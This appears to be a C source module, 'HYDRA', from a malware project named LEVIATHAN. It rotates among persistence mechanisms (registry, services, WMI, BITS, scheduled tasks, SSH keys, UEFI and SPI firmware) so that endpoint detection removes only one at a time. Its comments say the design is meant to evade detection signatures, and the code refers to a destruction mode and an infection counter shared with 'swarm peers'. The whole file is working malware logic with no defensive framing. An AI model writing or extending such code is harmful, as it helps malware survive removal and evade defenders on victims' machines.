/*
 * LEVIATHAN — HYDRA (Tier 13, Special)
 * Multi-head persistence mutation. Each tick picks a different
 * persistence primitive (registry, service, WMI, BITS, schtasks,
 * ssh_keys, UEFI, SPI) and re-lays it so that any single purge by
 * the host's EDR only removes one "head" — the others keep us alive.
 *
 * The selection rotates deterministically per tick so we never re-lay
 * the same primitive twice in a row, which avoids the "fingerprint
 * storm" signature that gives away classic multi-vector persistence.
 */

#include "../include/roles.h"

typedef void (*persist_fn)(void);

static const persist_fn g_hydra_heads[] = {
    lv_persist_windows_registry,
    lv_persist_windows_service,
    lv_persist_windows_wmi,
    lv_persist_windows_bits,
    lv_persist_windows_schtasks,
    lv_persist_ssh_keys,
    lv_persist_uefi_dxe,
    lv_persist_firmware_spi
};
#define N_HEADS (sizeof(g_hydra_heads)/sizeof(g_hydra_heads[0]))

static u32 g_hydra_idx;

void lv_role_hydra(void) {
    /* Don't fire during MODE_DESTRUCTION — we don't want to re-lay
     * persistence while actively bleeding out. */
    if (g_state.mode == MODE_DESTRUCTION) return;

    persist_fn fn = g_hydra_heads[g_hydra_idx % N_HEADS];
    g_hydra_idx++;
    if (fn) fn();

    /* Hydra bumps infection_count so swarm peers see us compatible. */
    InterlockedIncrement((volatile LONG *)&g_state.infection_count);
}
